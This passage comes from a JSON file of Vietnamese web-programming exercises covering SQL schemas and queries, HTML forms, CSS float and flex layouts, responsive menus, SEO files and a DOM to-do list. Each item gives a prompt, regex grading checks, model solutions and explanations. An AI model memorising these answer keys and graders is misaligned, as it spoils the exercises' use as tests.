   "prompt": "Viết lệnh SQL tạo các bảng cho trang bán hàng:\n1. `users`: username và email không trùng nhau, mật khẩu.\n2. `products`: tên, giá, tồn kho.\n3. `orders`: thuộc về một người dùng, ngày đặt.\n4. Một đơn có nhiều sản phẩm, một sản phẩm nằm trong nhiều đơn; lưu số lượng và giá lúc mua.\nCó đủ khóa chính, khóa ngoại.",
   "checks": [
    {
     "t": "Khóa chính tự tăng",
     "r": "auto_increment\\s+primary\\s+key|primary\\s+key\\s+auto_increment|auto_increment[\\s\\S]*primary\\s+key\\s*\\("
    },
    {
     "t": "`UNIQUE` cho username và email",
     "r": "(unique[\\s\\S]*){2}"
    },
    {
     "t": "Mật khẩu đủ dài cho chuỗi băm",
     "r": "password\\s+varchar\\s*\\(\\s*(255|[6-9]\\d|1\\d\\d|2\\d\\d)"
    },
    {
     "t": "Giá dùng `DECIMAL` hoặc `INT`",
     "r": "price\\s+(decimal|int)"
    },
    {
     "t": "Khóa ngoại từ `orders` tới `users`",
     "r": "references\\s+users"
    },
    {
     "t": "Bảng trung gian có hai khóa ngoại",
     "r": "references\\s+orders[\\s\\S]*references\\s+products|references\\s+products[\\s\\S]*references\\s+orders"
    },
    {
     "t": "Khóa chính ghép của bảng trung gian",
     "r": "primary\\s+key\\s*\\(\\s*\\w+\\s*,\\s*\\w+\\s*\\)"
    }
   ],
   "files": [
    {
     "name": "schema.sql",
     "code": "CREATE TABLE users (\n  id INT AUTO_INCREMENT PRIMARY KEY,\n  username VARCHAR(20) NOT NULL UNIQUE,\n  email VARCHAR(100) NOT NULL UNIQUE,\n  password VARCHAR(255) NOT NULL\n);\n\nCREATE TABLE products (\n  id INT AUTO_INCREMENT PRIMARY KEY,\n  name VARCHAR(40) NOT NULL,\n  price DECIMAL(10,2) NOT NULL,\n  stock INT NOT NULL DEFAULT 0\n);\n\nCREATE TABLE orders (\n  id INT AUTO_INCREMENT PRIMARY KEY,\n  user_id INT NOT NULL,\n  created_at DATETIME DEFAULT CURRENT_TIMESTAMP,\n  FOREIGN KEY (user_id) REFERENCES users(id)\n);\n\nCREATE TABLE order_items (\n  order_id INT NOT NULL,\n  product_id INT NOT NULL,\n  quantity INT NOT NULL,\n  price DECIMAL(10,2) NOT NULL,\n  PRIMARY KEY (order_id, product_id),\n  FOREIGN KEY (order_id) REFERENCES orders(id),\n  FOREIGN KEY (product_id) REFERENCES products(id)\n);"
    }
   ],
   "expect": "4 bảng: users, products, orders, order_items. Quan hệ: users 1–N orders; orders N–N products qua order_items.",
   "why": "1. Quan hệ 1–N: khóa ngoại ở **phía N** (`orders.user_id`).\n2. Quan hệ N–N: cần **bảng trung gian** `order_items`.\n3. Lưu lại `price` lúc mua, vì giá sản phẩm có thể đổi sau này.\n4. Bảng được tham chiếu phải tạo **trước**.",
   "lang": [
    "SQL"
   ]
  },
  {
   "id": "sql-queries",
   "group": "SQL",
   "lo": "L.O.3.2",
   "kind": "php",
   "title": "Tám câu truy vấn hay gặp",
   "source": "Đề cương L.O.3.2; slide chương 5",
   "prompt": "Dùng các bảng ở bài trước, viết câu SQL:\n1. Thêm sản phẩm \"Bàn phím\", giá 200000, tồn 10.\n2. Tăng giá 10% cho mọi sản phẩm có giá dưới 100000.\n3. Xóa sản phẩm có id 7.\n4. Sản phẩm có tên chứa \"chuột\", sắp giá giảm dần, lấy 5 dòng.\n5. Trang thứ 3 của danh sách sản phẩm, mỗi trang 10 dòng.\n6. Tên người dùng và số đơn hàng, **kể cả người chưa đặt đơn nào**.\n7. Tổng tiền của từng đơn hàng.\n8. Sản phẩm bán được trên 100 cái, kèm tổng số lượng.",
   "checks": [
    {
     "t": "INSERT có tên cột",
     "r": "insert\\s+into\\s+products\\s*\\("
    },
    {
     "t": "UPDATE có `SET` và `WHERE`",
     "r": "update\\s+products\\s+set[\\s\\S]*?where"
    },
    {
     "t": "DELETE có `WHERE`",
     "r": "delete\\s+from\\s+products\\s+where"
    },
    {
     "t": "`LIKE '%...%'`",
     "r": "like\\s+'%"
    },
    {
     "t": "Sắp giảm dần và `LIMIT`",
     "r": "order\\s+by\\s+price\\s+desc\\s+limit"
    },
    {
     "t": "Trang 3: `LIMIT 10 OFFSET 20` hoặc `LIMIT 20, 10`",
     "r": "limit\\s+10\\s+offset\\s+20|limit\\s+20\\s*,\\s*10"
    },
    {
     "t": "`LEFT JOIN` cho câu 6",
     "r": "left\\s+join"
    },
    {
     "t": "`SUM(quantity * price)`",
     "r": "sum\\([^)]*\\*"
    },
    {
     "t": "`GROUP BY` với `HAVING`",
     "r": "group\\s+by[\\s\\S]*having"
    }
   ],
   "files": [
    {
     "name": "queries.sql",
     "code": "-- 1\nINSERT INTO products (name, price, stock) VALUES ('Bàn phím', 200000, 10);\n-- 2\nUPDATE products SET price = price * 1.1 WHERE price < 100000;\n-- 3\nDELETE FROM products WHERE id = 7;\n-- 4\nSELECT * FROM products WHERE name LIKE '%chuột%' ORDER BY price DESC LIMIT 5;\n-- 5\nSELECT * FROM products ORDER BY id LIMIT 10 OFFSET 20;\n-- 6\nSELECT u.username, COUNT(o.id) AS so_don\nFROM users u LEFT JOIN orders o ON o.user_id = u.id\nGROUP BY u.id, u.username;\n-- 7\nSELECT order_id, SUM(quantity * price) AS tong\nFROM order_items\nGROUP BY order_id;\n-- 8\nSELECT p.name, SUM(i.quantity) AS da_ban\nFROM products p JOIN order_items i ON i.product_id = p.id\nGROUP BY p.id, p.name\nHAVING SUM(i.quantity) > 100;"
    }
   ],
   "expect": "Mỗi yêu cầu một câu SQL, kết thúc bằng dấu chấm phẩy.",
   "why": "**Câu 6:** phải `COUNT(o.id)`, không phải `COUNT(*)`. Người chưa có đơn vẫn có một dòng toàn NULL, `COUNT(*)` sẽ đếm thành 1.\n**Câu 8:** điều kiện trên tổng phải đặt ở `HAVING`, vì `WHERE` chạy trước khi gom nhóm.\n**Thứ tự mệnh đề:** SELECT, FROM, JOIN, WHERE, GROUP BY, HAVING, ORDER BY, LIMIT.",
   "lang": [
    "SQL"
   ]
  },
  {
   "id": "table-form",
   "group": "Lab 01 – HTML và CSS",
   "lo": "L.O.1.2",
   "kind": "web",
   "title": "Trang HTML5 có bảng, danh sách và form",
   "source": "Lab 01, phần 1 bài 2 (dạng rút gọn)",
   "prompt": "Viết một trang HTML5 đúng chuẩn gồm:\n1. Tiêu đề trang (hiện trên tab) là \"Đăng ký tour\".\n2. Tiêu đề lớn \"Tour du lịch\" và một danh sách không thứ tự gồm: San Francisco, New York.\n3. Bảng có viền, 2 cột \"Tour\", \"Giá\"; hàng cuối gộp 2 cột ghi \"Giá đã gồm thuế\".\n4. Form gửi bằng POST tới `dangky.php`: ô họ tên, ô email, hộp chọn thành phố (San Francisco, New York), nút Gửi và Xóa.",
   "checks": [
    {
     "t": "Khai báo `<!DOCTYPE html>`",
     "r": "<!doctype html>"
    },
    {
     "t": "`<title>` nằm trong `<head>`",
     "r": "<head>[\\s\\S]*<title>[\\s\\S]*</head>"
    },
    {
     "t": "Có `<meta charset>`",
     "r": "<meta[^>]+charset"
    },
    {
     "t": "Danh sách `<ul>` và `<li>`",
     "r": "<ul[\\s\\S]*<li"
    },
    {
     "t": "Gộp 2 cột bằng `colspan=\"2\"`",
     "r": "colspan\\s*=\\s*[\"']?2"
    },
    {
     "t": "Form có `method=\"post\"` và `action`",
     "r": "<form[^>]*(method=[\"']post[\"'][^>]*action|action[^>]*method=[\"']post)"
    },
    {
     "t": "Các ô nhập có `name`",
     "r": "<input[^>]+name="
    },
    {
     "t": "Hộp chọn `<select>` với `<option>`",
     "r": "<select[\\s\\S]*<option"
    },
    {
     "t": "Nút submit và reset",
     "r": "type=[\"']submit[\"'][\\s\\S]*type=[\"']reset[\"']"
    }
   ],
   "files": [
    {
     "name": "index.html",
     "code": "<!DOCTYPE html>\n<html lang=\"vi\">\n<head>\n  <meta charset=\"UTF-8\">\n  <title>Đăng ký tour</title>\n</head>\n<body>\n  <h1>Tour du lịch</h1>\n  <ul>\n    <li>San Francisco</li>\n    <li>New York</li>\n  </ul>\n  <table border=\"1\">\n    <tr><th>Tour</th><th>Giá</th></tr>\n    <tr><td>San Francisco</td><td>1000 USD</td></tr>\n    <tr><td>New York</td><td>1200 USD</td></tr>\n    <tr><td colspan=\"2\">Giá đã gồm thuế</td></tr>\n  </table>\n  <form method=\"post\" action=\"dangky.php\">\n    <p>\n      <label for=\"hoten\">Họ tên</label>\n      <input type=\"text\" id=\"hoten\" name=\"hoten\">\n    </p>\n    <p>\n      <label for=\"email\">Email</label>\n      <input type=\"email\" id=\"email\" name=\"email\">\n    </p>\n    <p>\n      <label for=\"tp\">Thành phố</label>\n      <select id=\"tp\" name=\"tp\">\n        <option value=\"sf\">San Francisco</option>\n        <option value=\"ny\">New York</option>\n      </select>\n    </p>\n    <input type=\"submit\" value=\"Gửi\">\n    <input type=\"reset\" value=\"Xóa\">\n  </form>\n</body>\n</html>"
    }
   ],
   "expect": "",
   "why": "**Hay bị trừ điểm vì:** quên `name` ở ô nhập, đặt `<title>` ngoài `<head>`, quên đóng `</tr>`.\n`label for` phải trùng `id` của ô nhập.",
   "lang": [
    "HTML"
   ]
  },
  {
   "id": "css-three-ways",
   "group": "Lab 01 – HTML và CSS",
   "lo": "L.O.1.2",
   "kind": "web",
   "title": "Ba cách nhúng CSS",
   "source": "Lab 01, phần 2 bài 1",
   "prompt": "Viết một trang có 3 đoạn văn. Mỗi đoạn được tô màu bằng **một cách nhúng CSS khác nhau**:\n1. Đoạn 1 màu đỏ: inline.\n2. Đoạn 2 màu xanh dương, class `hai`: internal.\n3. Đoạn 3 màu xanh lá, id `ba`: external, tệp `style.css`.",
   "checks": [
    {
     "t": "Inline: thuộc tính `style` trên thẻ",
     "r": "<p[^>]+style\\s*="
    },
    {
     "t": "Internal: thẻ `<style>`",
     "r": "<style"
    },
    {
     "t": "External: `<link rel=\"stylesheet\" href=\"style.css\">`",
     "r": "<link[^>]+rel=[\"']stylesheet[\"']"
    },
    {
     "t": "Dùng `.hai` cho class",
     "r": "\\.hai\\s*\\{"
    },
    {
     "t": "Dùng `#ba` cho id",
     "r": "\\#ba\\s*\\{"
    }
   ],
   "files": [
    {
     "name": "index.html",
     "code": "<!DOCTYPE html>\n<html lang=\"vi\">\n<head>\n  <meta charset=\"UTF-8\">\n  <title>Ba cách nhúng CSS</title>\n  <link rel=\"stylesheet\" href=\"style.css\">\n  <style>\n    .hai { color: blue; }\n  </style>\n</head>\n<body>\n  <p style=\"color: red;\">Đoạn 1: inline</p>\n  <p class=\"hai\">Đoạn 2: internal</p>\n  <p id=\"ba\">Đoạn 3: external</p>\n</body>\n</html>"
    },
    {
     "name": "style.css",
     "code": "#ba { color: green; }"
    }
   ],
   "expect": "",
   "why": "Thứ tự mạnh yếu: inline mạnh nhất. Internal và external ngang nhau, cái viết **sau** thắng nếu cùng độ ưu tiên.",
   "lang": [
    "HTML",
    "CSS"
   ]
  },
  {
   "id": "layout-float",
   "group": "Lab 01 – HTML và CSS",
   "lo": "L.O.1.2",
   "kind": "web",
   "title": "Layout 3 cột bằng float",
   "source": "Lab 01, phần 2 bài 3–4; đề HK192 câu 4",
   "prompt": "Viết `index.html` và `style.css` tạo bố cục sau, rộng 700px và nằm **giữa** màn hình:\n1. Header: tiêu đề \"Khoa Khoa học và Kỹ thuật Máy tính\" căn giữa.\n2. Ba cột: trái 180px (danh sách 3 liên kết), giữa 340px (bảng Địa chỉ, SĐT), phải 180px (danh sách đánh số).\n3. Footer: đường kẻ trên, chữ \"Copyright ©2020\" căn giữa, nằm **dưới** cả ba cột.\nDùng `float`.",
   "checks": [
    {
     "t": "Liên kết tệp CSS",
     "r": "<link[^>]+stylesheet"
    },
    {
     "t": "Khung rộng 700px",
     "r": "width\\s*:\\s*700px"
    },
    {
     "t": "Canh giữa bằng `margin: 0 auto`",
     "r": "margin\\s*:[^;]*auto"
    },
    {
     "t": "Ba cột dùng `float`",
     "r": "(float\\s*:\\s*(left|right)[\\s\\S]*){1,}"
    },
    {
     "t": "Footer nằm dưới nhờ `clear: both`",
     "r": "clear\\s*:\\s*both"
    },
    {
     "t": "Danh sách `<ul>` và `<ol>`",
     "r": "<ul[\\s\\S]*<ol"
    },
    {
     "t": "Có bảng",
     "r": "<table"
    }
   ],
   "files": [
    {
     "name": "index.html",
     "code": "<!DOCTYPE html>\n<html lang=\"vi\">\n<head>\n  <meta charset=\"UTF-8\">\n  <title>Layout 3 cột</title>\n  <link rel=\"stylesheet\" href=\"style.css\">\n</head>\n<body>\n  <div class=\"container\">\n    <div class=\"header\">\n      <h1>Khoa Khoa học và Kỹ thuật Máy tính</h1>\n    </div>\n    <div class=\"col-left\">\n      <h2>Thông báo</h2>\n      <ul>\n        <li><a href=\"#\">Tin quản lý SV</a></li>\n        <li><a href=\"#\">Tuyển sinh ĐH</a></li>\n        <li><a href=\"#\">Tuyển sinh SĐH</a></li>\n      </ul>\n    </div>\n    <div class=\"col-mid\">\n      <h2>Liên hệ</h2>\n      <table border=\"1\">\n        <tr><td><b>Địa chỉ</b></td><td>Block A3, 268 Lý Thường Kiệt</td></tr>\n        <tr><td><b>SĐT</b></td><td>(+84 8) 865-8689</td></tr>\n      </table>\n    </div>\n    <div class=\"col-right\">\n      <h2>Liên kết</h2>\n      <ol>\n        <li><a href=\"#\">ĐH Quốc gia</a></li>\n        <li><a href=\"#\">Bộ GD-ĐT</a></li>\n        <li><a href=\"#\">TT KTĐT</a></li>\n      </ol>\n    </div>\n    <div class=\"footer\">Copyright &copy;2020</div>\n  </div>\n</body>\n</html>"
    },
    {
     "name": "style.css",
     "code": ".container { width: 700px; margin: 0 auto; }\nh1, h2 { text-align: center; }\nh1 { font-size: 24px; }\nh2 { font-size: 18px; }\n.col-left  { width: 180px; float: left; }\n.col-mid   { width: 340px; float: left; }\n.col-right { width: 180px; float: left; }\n.footer {\n  clear: both;\n  padding-top: 10px;\n  text-align: center;\n  border-top: 1px solid black;\n}"
    }
   ],
   "expect": "",
   "why": "1. `width` + `margin: 0 auto` đưa cả khung ra giữa.\n2. 180 + 340 + 180 = 700, vừa khít. Thêm border cho cột thì phải dùng `box-sizing: border-box`.\n3. `clear: both` ở footer để không bị kéo lên cạnh các cột.\n**Barem các năm:** HTML đúng bố cục, danh sách và bảng, ảnh, CSS căn chỉnh. Mỗi phần khoảng 0,5–0,75 điểm.",
   "lang": [
    "HTML",
    "CSS"
   ]
  },
  {
   "id": "layout-flex",
   "group": "Lab 01 – HTML và CSS",
   "lo": "L.O.1.2",
   "kind": "web",
   "title": "Thanh menu và 3 thẻ bằng flexbox",
   "source": "Đề HK212 lớp CN câu 3 (navbar và 3 mục)",
   "prompt": "Viết trang rộng 800px, nằm giữa:\n1. Thanh trên cùng: chữ \"HCMUT\" đậm ở bên trái, menu ngang \"Giới thiệu, Bản tin, Sinh viên\" ở bên phải.\n2. Bên dưới: 3 mục bằng nhau trên một hàng, mỗi mục có một ô ảnh (dùng `<div>` nền xám cao 120px) và tiêu đề căn giữa: Thông báo, Hoạt động SV, Học bổng.\n3. Footer có đường kẻ trên, chữ căn giữa.\nDùng `flex`.",
   "checks": [
    {
     "t": "Dùng `display: flex`",
     "r": "display\\s*:\\s*flex"
    },
    {
     "t": "Đẩy hai bên bằng `justify-content: space-between`",
     "r": "justify-content\\s*:\\s*space-between"
    },
    {
     "t": "Bỏ dấu chấm của menu bằng `list-style: none`",
     "r": "list-style(-type)?\\s*:\\s*none"
    },
    {
     "t": "Ba mục chia đều bằng `flex: 1` hoặc phần trăm",
     "r": "(flex\\s*:\\s*1|width\\s*:\\s*33)"
    },
    {
     "t": "Canh giữa trang",
     "r": "margin\\s*:[^;]*auto"
    },
    {
     "t": "Footer có `border-top`",
     "r": "border-top"
    }
   ],
   "files": [
    {
     "name": "index.html",
     "code": "<!DOCTYPE html>\n<html lang=\"vi\">\n<head>\n  <meta charset=\"UTF-8\">\n  <title>Trang chủ</title>\n  <link rel=\"stylesheet\" href=\"style.css\">\n</head>\n<body>\n  <header>\n    <div class=\"logo\">HCMUT</div>\n    <ul class=\"menu\">\n      <li><a href=\"#\">Giới thiệu</a></li>\n      <li><a href=\"#\">Bản tin</a></li>\n      <li><a href=\"#\">Sinh viên</a></li>\n    </ul>\n  </header>\n  <main>\n    <div class=\"item\"><div class=\"anh\"></div><h3>Thông báo</h3></div>\n    <div class=\"item\"><div class=\"anh\"></div><h3>Hoạt động SV</h3></div>\n    <div class=\"item\"><div class=\"anh\"></div><h3>Học bổng</h3></div>\n  </main>\n  <footer>Đại học Bách Khoa Thành phố Hồ Chí Minh</footer>\n</body>\n</html>"
    },
    {
     "name": "style.css",
     "code": "body { width: 800px; margin: 0 auto; }\nheader {\n  display: flex;\n  justify-content: space-between;\n  align-items: center;\n}\n.logo { font-size: 25px; font-weight: bold; }\n.menu { display: flex; gap: 30px; list-style: none; }\nmain { display: flex; gap: 10px; }\n.item { flex: 1; text-align: center; }\n.anh { height: 120px; background: #cccccc; }\nfooter { border-top: 1px solid black; text-align: center; line-height: 50px; }"
    }
   ],
   "expect": "",
   "why": "• `justify-content: space-between`: phần tử đầu sát trái, phần tử cuối sát phải.\n• `flex: 1` cho cả ba mục: chia đều chiều rộng.\nĐáp án của trường dùng `float`. Cả hai cách đều được, nhưng trong một bài nên dùng thống nhất một cách.",
   "lang": [
    "HTML",
    "CSS"
   ]
  },
  {
   "id": "find-html-errors",
   "group": "Lab 01 – HTML và CSS",
   "lo": "L.O.4.2",
   "kind": "web",
   "title": "Tìm và sửa lỗi HTML",
   "source": "Đề HK191, HK212, HK221 câu 1 (1 điểm)",
   "prompt": "Tài liệu trong ô `index.html` có **4 lỗi**. Hãy sửa trực tiếp cho đúng chuẩn HTML5. Khi thi, nhớ **nêu tên từng lỗi** trước khi viết lại.",
   "checks": [
    {
     "t": "`<title>` nằm trong `<head>`",
     "r": "<head>[\\s\\S]*<title>[\\s\\S]*</head>"
    },
    {
     "t": "Dùng `background-color`",
     "r": "background-color\\s*:\\s*yellow"
    },
    {
     "t": "`target=\"_blank\"`",
     "r": "target=[\"']_blank[\"']"
    },
    {
     "t": "`</p>` đóng trước `</div>`",
     "r": "</a>\\s*</p>\\s*</div>"
    }
   ],
   "files": [
    {
     "name": "index.html",
     "code": "<!DOCTYPE html>\n<html>\n<head>\n  <title>Trường Đại Học Bách Khoa</title>\n  <meta charset=\"UTF-8\">\n  <style type=\"text/css\">\n    a:link { color: blue }\n    .wrapper { background-color: yellow; }\n  </style>\n</head>\n<body>\n  <div class=\"wrapper\">\n    <h1>Khoa KH&amp;KT Máy Tính</h1>\n    <p>\n      <a href=\"https://cse.hcmut.edu.vn\" target=\"_blank\">Trang chủ</a>\n    </p>\n  </div>\n</body>\n</html>"
    }
   ],
   "starter": {
    "index.html": "<!DOCTYPE html>\n<html>\n<title>Trường Đại Học Bách Khoa</title>\n<head>\n  <meta charset=\"UTF-8\">\n  <style type=\"text/css\">\n    a:link { color: blue }\n    .wrapper { bgcolor: yellow; }\n  </style>\n</head>\n<body>\n  <div class=\"wrapper\">\n    <h1>Khoa KH&amp;KT Máy Tính</h1>\n    <p>\n      <a href=\"https://cse.hcmut.edu.vn\" target=\"blank\">Trang chủ</a>\n  </div>\n  </p>\n</body>\n</html>"
   },
   "expect": "",
   "why": "4 lỗi: `<title>` ngoài `<head>`; `bgcolor` không phải thuộc tính CSS; `target` thiếu dấu gạch dưới; `<p>` và `<div>` đóng chéo.\n**Danh sách soát lỗi khi thi:** vị trí `<title>` → tên thuộc tính CSS → `href`/`src` đúng thẻ → thẻ mở và đóng khớp nhau → `&` viết thành `&amp;` → thẻ đóng thiếu dấu `/`.",
   "lang": [
    "HTML"
   ]
  },
  {
   "id": "seo-page",
   "group": "Lab 01 – HTML và CSS",
   "lo": "L.O.1.3",
   "kind": "web",
   "title": "Trang bài viết chuẩn SEO, robots.txt và sitemap.xml",
   "source": "Slide SEO; slide PHP – MVC",
   "prompt": "Viết ba tệp cho trang bài viết \"Cách chọn bàn phím cơ\" tại `https://example.com/cach-chon-ban-phim-co`:\n1. `index.html`: có title, meta description, viewport, canonical; thẻ ngữ nghĩa; một `<h1>` và ít nhất hai `<h2>`; ảnh có `alt`; liên kết có chữ mô tả rõ.\n2. `robots.txt`: cho phép mọi bot, chặn `/admin/`, khai báo sitemap.\n3. `sitemap.xml`: khai báo URL của bài viết.",
   "checks": [
    {
     "t": "`<title>` có từ khóa",
     "r": "<title>[^<]*bàn phím"
    },
    {
     "t": "`<meta name=\"description\">`",
     "r": "<meta[^>]+name=[\"']description[\"']"
    },
    {
     "t": "`rel=\"canonical\"`",
     "r": "rel=[\"']canonical[\"']"
    },
    {
     "t": "Thẻ ngữ nghĩa `header`, `main`/`article`, `footer`",
     "r": "<header[\\s\\S]*<(main|article)[\\s\\S]*<footer"
    },
    {
     "t": "Một `<h1>` và hai `<h2>`",
     "r": "^(?=[\\s\\S]*<h1)(?![\\s\\S]*<h1[\\s\\S]*<h1)[\\s\\S]*<h2[\\s\\S]*<h2"
    },
    {
     "t": "Ảnh có `alt`",
     "r": "<img[^>]+alt=[\"'][^\"']+"
    },
    {
     "t": "robots.txt: `User-agent` và `Disallow`",
     "r": "User-agent:\\s*\\*[\\s\\S]*Disallow:\\s*/admin/"
    },
    {
     "t": "sitemap.xml: `<urlset>`, `<url>`, `<loc>`",
     "r": "<urlset[\\s\\S]*<url>[\\s\\S]*<loc>"
    }
   ],
   "files": [
    {
     "name": "index.html",
     "code": "<!DOCTYPE html>\n<html lang=\"vi\">\n<head>\n  <meta charset=\"UTF-8\">\n  <meta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\">\n  <title>Cách chọn bàn phím cơ cho người mới</title>\n  <meta name=\"description\" content=\"Hướng dẫn chọn switch, kích thước và mức giá bàn phím cơ cho người mới.\">\n  <link rel=\"canonical\" href=\"https://example.com/cach-chon-ban-phim-co\">\n</head>\n<body>\n  <header>\n    <nav><a href=\"/\">Trang chủ</a></nav>\n  </header>\n  <main>\n    <article>\n      <h1>Cách chọn bàn phím cơ</h1>\n      <h2>Chọn switch</h2>\n      <p>Switch quyết định cảm giác gõ và độ ồn.</p>\n      <img src=\"ban-phim-co-87-phim.jpg\" alt=\"Bàn phím cơ 87 phím màu trắng\">\n      <h2>Chọn kích thước</h2>\n      <p>Xem thêm <a href=\"/so-sanh-kich-thuoc-ban-phim\">so sánh các kích thước bàn phím</a>.</p>\n    </article>\n  </main>\n  <footer>Liên hệ: <a href=\"mailto:shop@example.com\">shop@example.com</a></footer>\n</body>\n</html>"
    },
    {
     "name": "robots.txt",
     "code": "User-agent: *\nDisallow: /admin/\nSitemap: https://example.com/sitemap.xml"
    },
    {
     "name": "sitemap.xml",
     "code": "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n<urlset xmlns=\"http://www.sitemaps.org/schemas/sitemap/0.9\">\n  <url>\n    <loc>https://example.com/cach-chon-ban-phim-co</loc>\n    <lastmod>2026-12-25</lastmod>\n    <changefreq>monthly</changefreq>\n    <priority>0.8</priority>\n  </url>\n</urlset>"
    }
   ],
   "expect": "",
   "why": "Slide dùng khai báo sitemap cũ của Google (0.84), chuẩn hiện nay là `sitemaps.org/schemas/sitemap/0.9`.\nKhông nhảy cấp tiêu đề (h2 rồi h4). Tên tệp ảnh cũng nên chứa từ khóa.",
   "lang": [
    "HTML"
   ]
  },
  {
   "id": "rwd-menu",
   "group": "Lab 02 – Responsive, JavaScript, DOM",
   "lo": "L.O.1.2",
   "kind": "web",
   "title": "Trang responsive với menu ẩn/hiện",
   "source": "Lab 02, phần 1 bài 1",
   "prompt": "Viết một trang có menu ngang 3 mục và 3 ô nội dung.\n1. Màn hình **trên 768px**: menu nằm ngang, 3 ô trên một hàng.\n2. Màn hình **từ 768px trở xuống**: ẩn menu, hiện nút \"☰ Menu\"; bấm nút thì menu hiện/ẩn theo chiều dọc; mỗi ô chiếm cả hàng.\nTrang chạy thử đang hẹp hay rộng tùy màn hình của bạn, hãy thử thu nhỏ cửa sổ.",
   "checks": [
    {
     "t": "Thẻ `<meta name=\"viewport\">`",
     "r": "<meta[^>]+viewport"
    },
    {
     "t": "`@media (max-width: 768px)`",
     "r": "@media[^{]*max-width\\s*:\\s*768px"
    },
    {
     "t": "Nút ẩn trên màn hình lớn (`display: none`)",
     "r": "display\\s*:\\s*none"
    },
    {
     "t": "Bắt sự kiện bấm nút",
     "r": "onclick|addEventListener"
    },
    {
     "t": "Bật/tắt bằng `classList.toggle`",
     "r": "classList\\.toggle"
    },
    {
     "t": "Ô nội dung rộng 100% hoặc xếp dọc trên di động",
     "r": "width\\s*:\\s*100%|flex-direction\\s*:\\s*column|display\\s*:\\s*block"
    }
   ],
   "files": [
    {
     "name": "index.html",
     "code": "<!DOCTYPE html>\n<html lang=\"vi\">\n<head>\n  <meta charset=\"UTF-8\">\n  <meta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\">\n  <title>Trang responsive</title>\n  <link rel=\"stylesheet\" href=\"style.css\">\n</head>\n<body>\n  <button id=\"btnMenu\">☰ Menu</button>\n  <nav id=\"menu\">\n    <a href=\"#\">Trang chủ</a>\n    <a href=\"#\">Sản phẩm</a>\n    <a href=\"#\">Liên hệ</a>\n  </nav>\n  <div class=\"row\">\n    <div class=\"box\">Ô 1</div>\n    <div class=\"box\">Ô 2</div>\n    <div class=\"box\">Ô 3</div>\n  </div>\n  <script src=\"script.js\"></script>\n</body>\n</html>"
    },
    {
     "name": "style.css",
     "code": "* { box-sizing: border-box; }\n#btnMenu { display: none; }\n#menu { display: flex; background: #333333; }\n#menu a { color: white; padding: 12px; text-decoration: none; }\n.row { display: flex; }\n.box { width: 33.33%; padding: 30px; border: 1px solid gray; }\n\n@media (max-width: 768px) {\n  #btnMenu { display: block; }\n  #menu { display: none; }\n  #menu.mo { display: flex; flex-direction: column; }\n  .row { flex-direction: column; }\n  .box { width: 100%; }\n}"
    },
    {
     "name": "script.js",
     "code": "document.getElementById(\"btnMenu\").addEventListener(\"click\", function () {\n  document.getElementById(\"menu\").classList.toggle(\"mo\");\n});"
    }
   ],
   "expect": "",
   "why": "1. Khối `@media` phải viết **sau** CSS thường thì mới đè được.\n2. `#menu.mo` có độ ưu tiên cao hơn `#menu` nên hiện được menu khi có class `mo`.",
   "lang": [
    "HTML",
    "CSS",
    "JavaScript"
   ]
  },
  {
   "id": "todo",
   "group": "Lab 02 – Responsive, JavaScript, DOM",
   "lo": "L.O.1.2",
   "kind": "web",
   "title": "To-Do List bằng DOM",
   "source": "Lab 02, phần 2 bài 1",
   "prompt": "Viết ứng dụng danh sách công việc:\n1. **Thêm:** nhập nội dung, bấm nút hoặc nhấn Enter thì thêm vào `<ul>`. Bỏ qua nội dung rỗng.\n2. **Hoàn thành:** bấm vào một mục thì gạch ngang, bấm lại thì bỏ gạch.\n3. **Xóa:** mỗi mục có nút \"Xóa\"; bấm nút không được kích hoạt việc gạch ngang.\nPhải dùng `createElement`, `appendChild`, `classList.toggle`, `stopPropagation`, `remove`.",
   "checks": [
    {
     "t": "Lấy ô nhập và danh sách bằng `getElementById` hoặc `querySelector`",
     "r": "getElementById|querySelector"
    },
    {
     "t": "Bỏ qua nội dung rỗng (`trim`)",
     "r": "trim\\(\\)"
    },
    {
     "t": "Tạo phần tử bằng `createElement`",
     "r": "createElement"
    },
    {
     "t": "Chèn bằng `appendChild`",
     "r": "appendChild|\\.append\\("
    },
    {
     "t": "`classList.toggle(\"completed\")`",
     "r": "classList\\.toggle"
    },
    {
     "t": "`stopPropagation()` ở nút Xóa",
     "r": "stopPropagation"
    },
    {
     "t": "Xóa bằng `remove()`",
     "r": "\\.remove\\(\\)|removeChild"
    },
    {
     "t": "Nhấn Enter cũng thêm được",
     "r": "Enter|submit"
    },
    {
     "t": "CSS gạch ngang",
     "r": "line-through"
    }
   ],
   "files": [
    {
     "name": "index.html",
     "code": "<!DOCTYPE html>\n<html lang=\"vi\">\n<head>\n  <meta charset=\"UTF-8\">\n  <title>To-Do List</title>\n  <style>\n    li { cursor: pointer; margin: 6px 0; }\n    .completed { text-decoration: line-through; color: gray; }\n  </style>\n</head>\n<body>\n  <h1>Công việc</h1>\n  <input type=\"text\" id=\"noiDung\" placeholder=\"Nhập công việc\">\n  <button id=\"btnThem\">Thêm</button>\n  <ul id=\"danhSach\"></ul>\n  <script src=\"script.js\"></script>\n</body>\n</html>"
    },
    {
     "name": "script.js",
     "code": "var input = document.getElementById(\"noiDung\");\nvar ul = document.getElementById(\"danhSach\");\n\nfunction them() {\n  var text = input.value.trim();\n  if (text === \"\") return;\n\n  var li = document.createElement(\"li\");\n  li.textContent = text + \" \";\n  li.addEventListener(\"click\", function () {\n    li.classList.toggle(\"completed\");\n  });\n\n  var btn = document.createElement(\"button\");\n  btn.textContent = \"Xóa\";\n  btn.addEventListener(\"click\", function (e) {\n    e.stopPropagation();\n    li.remove();\n  });\n\n  li.appendChild(btn);\n  ul.appendChild(li);\n  input.value = \"\";\n  input.focus();\n}\n\ndocument.getElementById(\"btnThem\").addEventListener(\"click\", them);\ninput.addEventListener(\"keydown\", function (e) {\n  if (e.key === \"Enter\") them();\n});"
    }
   ],
   "expect": "",
   "why": "1. Gán `textContent` **trước** khi thêm nút, vì gán `textContent` sẽ xóa mọi phần tử con.\n2. Không có `stopPropagation()` thì click nút Xóa sẽ lan lên `<li>`.\n3. Dùng `textContent` thay cho `innerHTML` để tránh XSS.",
   "lang": [
    "JavaScript"
   ]
  },
  {
   "id": "calc-js",
   "group": "Lab 02 – Responsive, JavaScript, DOM",
   "lo": "L.O.1.2",
   "kind": "web",
   "title": "Máy tính 5 phép bằng JavaScript",
